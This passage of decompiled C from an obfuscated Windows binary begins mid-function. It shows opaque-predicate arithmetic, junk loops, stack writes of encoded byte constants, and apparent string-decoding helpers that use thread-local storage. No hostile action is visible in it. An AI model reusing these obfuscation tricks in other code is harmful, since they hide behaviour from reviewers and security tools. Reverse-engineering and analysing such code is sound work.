                       (bVar38 | (uVar20 * 0xec15800 | uVar20 * -0x7f9e27d5 >> 0x15) ==
                                 (uVar30 * 0xec15800 | uVar30 * -0x7f9e27d5 >> 0x15)))) {
              *(undefined8 *)((longlong)puVar27 + -8) = 0x14005e869;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)((longlong)puVar27 + lVar9);
              *(undefined8 *)((longlong)puVar27 + lVar9 + -8) = 0x14005e879;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)((longlong)puVar27 + lVar10 + lVar9);
              *(undefined8 *)((longlong)puVar27 + lVar10 + lVar9 + -8) = 0x14005e889;
              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0x6316758f;
              uVar15 = (*puVar17 ^ 0x80345f3e) * -0x61c8864f;
              uVar15 = uVar15 ^ uVar15 >> 7;
              *pdVar21 = (double)(int)uVar15;
              *puVar17 = (uint)(longlong)*pdVar21;
              *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9) = 0x16;
              *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 1) = 0x69;
              *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 2) = 0x33;
              *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 3) = 0x62;
              uVar35 = CONCAT44(uVar15,uVar15);
              *(undefined8 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + -8) = 0x14005e8e3;
              lVar12 = FUN_1400a69b0();
              puVar26 = (undefined1 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9);
              *(undefined8 *)((longlong)puVar27 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
            uVar15 = 0;
            do {
              uVar15 = uVar15 + 1;
            } while (uVar15 < ((uint)&local_45 & 3) + 1);
          }
          local_6c = (int)&local_6c + 0x3ebc176d;
          puStack_2a8 = &LAB_14005e9ef;
          uVar15 = local_44 ^ (uint)&local_45 ^ 0xaf3b08ae;
          uVar16 = uVar15 + 0xcc412624;
          uStack_204 = (uVar16 + (uVar15 ^ uVar16) * -0x33bed9db >> 0x12 & 1) == 0;
          puVar27 = (undefined8 *)puVar26;
          SVar22 = SStack_248;
          if (!(bool)uStack_204) {
            uVar15 = 0;
            do {
              uVar15 = uVar15 + 1;
            } while (uVar15 < ((uint)&local_45 & 3) + 1);
            uVar20 = (uint)&local_45;
            uVar32 = (ulonglong)&local_45 & 0xffffffff;
            uVar15 = local_4c ^ uVar20 ^ 0xdce80da5;
            uVar16 = local_4c ^ uVar20 ^ 0x58e2f42c;
            lVar9 = uVar32 + (ulonglong)
                             ((uVar15 * 0x1a3bda80 ^ uVar15 * -0x49cb884b >> 0xd) & 0x3ff) * 0x3f1;
            uVar32 = (uVar32 + (ulonglong)
                               (uVar16 + 0xd78982a6 + (uVar16 ^ uVar16 + 0xd78982a6) * -0x28767d59 &
                               0x3ff) * 0x3f1) * 0xd;
            uVar34 = uVar32 % 0x3f1 + lVar9 * 2 + ((ulonglong)(lVar9 * 2) / 0x3f1) * -0x3f1;
            auVar5._8_8_ = 0;
            auVar5._0_8_ = uVar34;
            bVar38 = (uVar32 + lVar9 * 2) % 0x3f1 ==
                     uVar34 + SUB168(auVar5 * ZEXT816(0x40f391612c6681),8) * -0x3f1;
            uVar15 = local_4c ^ 0x3de78108;
            uVar16 = local_4c ^ 0x3de78108;
            if (((local_4c ^ uVar20 ^ 0x74d3) * 0x35069735 >> 0x10 & 1) == 0) {
              bVar38 = bVar38 && uVar15 + 0x95c74f8b + (uVar15 ^ uVar15 + 0x95c74f8b) * -0x6a38b075
                                 == uVar16 + 0x95c74f8b +
                                    (uVar16 ^ uVar16 + 0x95c74f8b) * -0x6a38b075;
            }
            uVar15 = local_4c + 0x5b82aa6e ^ 0xa16b846;
            uVar16 = local_4c + 0x5b82aa6e ^ 0xa16b846;
            uVar20 = local_4c + 0x61aa362c ^ 0x7f7a0f26;
            uVar30 = local_4c + 0x61aa362c ^ 0x7f7a0f26;
            if (!(bool)((bVar38 | (uVar15 * -0x5f6eb800 | uVar15 * 0x51941229 >> 0x15) ==
                                  (uVar16 * -0x5f6eb800 | uVar16 * 0x51941229 >> 0x15) + 1) &
                       (bVar38 | (uVar20 * -0x7e37a800 | uVar20 * 0x1ed0390b >> 0x15) ==
                                 (uVar30 * -0x7e37a800 | uVar30 * 0x1ed0390b >> 0x15)))) {
              *(undefined8 *)(puVar26 + -8) = 0x14005eca7;
              lVar9 = FUN_1400a69b0();
              lVar9 = -lVar9;
              puVar17 = (uint *)(puVar26 + lVar9);
              *(undefined8 *)(puVar26 + lVar9 + -8) = 0x14005ecb7;
              lVar10 = FUN_1400a69b0();
              lVar10 = -lVar10;
              pdVar21 = (double *)(puVar26 + lVar10 + lVar9);
              *(undefined8 *)(puVar26 + lVar10 + lVar9 + -8) = 0x14005ecc7;
              lVar11 = FUN_1400a69b0();
              lVar11 = -lVar11;
              *puVar17 = 0x292c6460;
              uVar15 = (*puVar17 ^ 0x81a97560) * -0x61c8864f;
              uVar15 = uVar15 ^ uVar15 >> 7;
              *pdVar21 = (double)(int)uVar15;
              *puVar17 = (uint)(longlong)*pdVar21;
              puVar26[lVar11 + lVar10 + lVar9] = 0x4d;
              puVar26[lVar11 + lVar10 + lVar9 + 1] = 0x4c;
              puVar26[lVar11 + lVar10 + lVar9 + 2] = 0x4d;
              puVar26[lVar11 + lVar10 + lVar9 + 3] = 0x14;
              uVar35 = CONCAT44(uVar15,uVar15);
              *(undefined8 *)(puVar26 + lVar11 + lVar10 + lVar9 + -8) = 0x14005ed21;
              lVar12 = FUN_1400a69b0();
              puVar27 = (undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9);
              *(undefined8 *)(puVar26 + -lVar12 + lVar11 + lVar10 + lVar9) = uVar35;
            }
          }
          uVar15 = local_44 ^ (uint)&local_45 ^ 0xaab4dd3d;
          uVar16 = uVar15 + 0xf19e5553;
          uStack_20c = (uVar16 + (uVar15 ^ uVar16) * -0xe61aaad >> 0x1c & 1) == 0;
          if (!(bool)uStack_20c) {
            puStack_310 = &LAB_14005edb5;
            uVar15 = 0;
            do {
              uVar15 = uVar15 + 1;
            } while (uVar15 < ((uint)&local_45 & 3) + 1);
            puStack_368 = &LAB_14005ee2d;
          }
          local_5c = (int)&local_5c + 0xa5a15ae9;
          uVar15 = local_64 * -0x61c8864f + 0x8d60e26e;
          uVar15 = (uVar15 ^ uVar15 >> 6) + local_58[0] * 0x2423441c;
          uVar15 = (uVar15 ^ uVar15 >> 7) + local_68 * -0x55f0f179;
          uVar15 = (uVar15 ^ uVar15 >> 8) + local_5c * 0x2ffad8f2;
          uVar15 = (uVar15 ^ uVar15 >> 9) + local_6c * -0x4a195ca3;
          uVar15 = (uVar15 ^ uVar15 >> 10) + local_60 * 0x3bd26dc8;
          uVar32 = (ulonglong)(uVar15 ^ uVar15 >> 0xb);
          uVar32 = uVar32 ^ uVar32 << 0x11;
          uVar15 = local_64 * -0x61c8864f + 0x2f3968bd;
          uVar15 = (uVar15 ^ uVar15 >> 7) + local_58[0] * 0x2423441c;
          uVar15 = (uVar15 ^ uVar15 >> 8) + local_68 * -0x55f0f179;
          uVar15 = (uVar15 ^ uVar15 >> 9) + local_5c * 0x2ffad8f2;
          uVar15 = (uVar15 ^ uVar15 >> 10) + local_6c * -0x4a195ca3;
          uVar15 = (uVar15 ^ uVar15 >> 0xb) + local_60 * 0x3bd26dc8;
          uVar34 = (ulonglong)(uVar15 ^ uVar15 >> 0xc);
          uVar34 = uVar34 ^ uVar34 << 0x11;
          if ((uVar33 ^ uVar32 ^ uVar34) == (SVar22 ^ uVar32 ^ uVar34)) goto LAB_14005f160;
        }
        uStack_214 = (((local_44 ^ (uint)&local_45) + 0x6a19e391 ^ 0x711989cf) * 0x352f800 >> 0x15 &
                     1) == 0;
        if (!(bool)uStack_214) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_218 = 0;
        }
        uVar15 = local_44 ^ (uint)&local_45 ^ 0xc8792e86;
        uStack_21c = ((uVar15 * -0x75676280 ^ uVar15 * 0x6515313b >> 0xd) >> 0xc & 1) == 0;
        if (!(bool)uStack_21c) {
          uVar15 = 0;
          do {
            uVar15 = uVar15 + 1;
          } while (uVar15 < ((uint)&local_45 & 3) + 1);
          uStack_220 = 0;
        }
        local_60 = (int)&local_60 + 0x755d9c5;
      }
    }
  }
LAB_14005f160:
  local_224 = (((local_44 ^ (uint)&local_45) + 0xede064fb ^ 0x7ff1ed6b) * -0x6dee766f >> 0x1e & 1)
              == 0;
  if (!(bool)local_224) {
    uVar15 = 0;
    do {
      uVar15 = uVar15 + 1;
    } while (uVar15 < ((uint)&local_45 & 3) + 1);
  }
  uVar15 = local_44 ^ (uint)&local_45 ^ 0xf90f2b9d;
  uVar16 = uVar15 + 0xa0ea77f6;
  local_22c = (uVar16 + (uVar15 ^ uVar16) * -0x5f158809 >> 7 & 1) == 0;
  if (!(bool)local_22c) {
    uVar33 = (ulonglong)(((uint)&local_45 & 3) + 1);
    uVar15 = 0;
    if (((local_58[2] ^ 0x2219b307) * 0x2ae11480 ^ (local_58[2] ^ 0x2219b307) * -0x71aa3dd7 >> 0xd)
        != ((local_58[2] ^ 0x2219b307) * 0x2ae11480 ^
           (local_58[2] ^ 0x2219b307) * -0x71aa3dd7 >> 0xd)) {
      uVar20 = (uint)&local_45;
      uVar15 = local_4c ^ uVar20 ^ 0x9975503c;
      uVar16 = local_4c ^ uVar20 ^ 0x2d221a6b;
      uVar32 = ((ulonglong)local_4c +
               (ulonglong)((uVar15 * 0x7a290f80 ^ uVar15 * -0x6b0bade1 >> 0xd) & 0x3ff) * 0xffd) *
               0xc;
      uVar34 = ((ulonglong)local_4c +
               (ulonglong)(uVar16 + 0x63c1322 + (uVar16 ^ uVar16 + 0x63c1322) * 0x63c1323 & 0x3ff) *
               0xffd) * 0x13;
      bVar38 = (uVar32 + uVar34) % 0xffd == (uVar32 % 0xffd + uVar34 % 0xffd) % 0xffd;
      uVar15 = local_4c + 0x384db3cf ^ 0x222aa8e8;
      uVar16 = local_4c + 0x384db3cf ^ 0x222aa8e8;
      if (((local_4c ^ uVar20 ^ 0x170bd) * 0x39df3e6d >> 0x10 & 1) == 0) {
        bVar38 = bVar38 && (uVar15 * 0x38d93800 | uVar15 * 0x1a671b27 >> 0x15) ==
                           (uVar16 * 0x38d93800 | uVar16 * 0x1a671b27 >> 0x15);
      }
      uVar15 = local_4c ^ 0x7d916fc8;
      uVar16 = local_4c ^ 0x7d916fc8;
      uVar20 = local_4c + 0x455d2d51 ^ 0x96abcd72;
      uVar30 = local_4c + 0x455d2d51 ^ 0x96abcd72;
      if (!(bool)((bVar38 | uVar15 + 0xf41aea75 + (uVar15 ^ uVar15 + 0xf41aea75) * -0xbe5158b ==
                            uVar16 + 0xf41aea76 + (uVar16 ^ uVar16 + 0xf41aea75) * -0xbe5158b) &
                 (bVar38 | (uVar20 * -0x48fee800 | uVar20 * -0x2c091fdd >> 0x15) ==
                           (uVar30 * -0x48fee800 | uVar30 * -0x2c091fdd >> 0x15)))) {
        *(undefined8 *)((longlong)puVar27 + -8) = 0x14005f4c8;
        lVar9 = FUN_1400a69b0();
        lVar9 = -lVar9;
        puVar17 = (uint *)((longlong)puVar27 + lVar9);
        *(undefined8 *)((longlong)puVar27 + lVar9 + -8) = 0x14005f4d8;
        lVar10 = FUN_1400a69b0();
        lVar10 = -lVar10;
        pdVar21 = (double *)((longlong)puVar27 + lVar10 + lVar9);
        *(undefined8 *)((longlong)puVar27 + lVar10 + lVar9 + -8) = 0x14005f4e8;
        lVar11 = FUN_1400a69b0();
        lVar11 = -lVar11;
        *puVar17 = 0xa9e20183;
        uVar15 = (*puVar17 ^ 0x519a6c3d) * -0x61c8864f;
        uVar15 = uVar15 ^ uVar15 >> 7;
        *pdVar21 = (double)(int)uVar15;
        *puVar17 = (uint)(longlong)*pdVar21;
        *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9) = 0x6a;
        *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 1) = 0x40;
        *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 2) = 0x57;
        *(undefined1 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + 3) = 8;
        uVar35 = CONCAT44(uVar15,uVar15);
        *(undefined8 *)((longlong)puVar27 + lVar11 + lVar10 + lVar9 + -8) = 0x14005f542;
        lVar12 = FUN_1400a69b0();
        *(undefined8 *)((longlong)puVar27 + ((lVar11 + lVar10 + lVar9) - lVar12)) = uVar35;
      }
      uVar15 = 0;
    }
    do {
      uVar15 = uVar15 + 1;
    } while (uVar15 < (uint)uVar33);
  }
  return;
}

/* ---- str_14005f650 @ 0x14005f650 ---- */
longlong str_14005f650(void)

{
  FUN_1400a5b00(0x1400a7aba,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xbe0);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xbe0;
}

/* ---- str_14005f6a0 @ 0x14005f6a0 ---- */
longlong str_14005f6a0(void)

{
  FUN_1400a4fb0(0x1400a7acc,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                0xc00);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 0xc00;
}

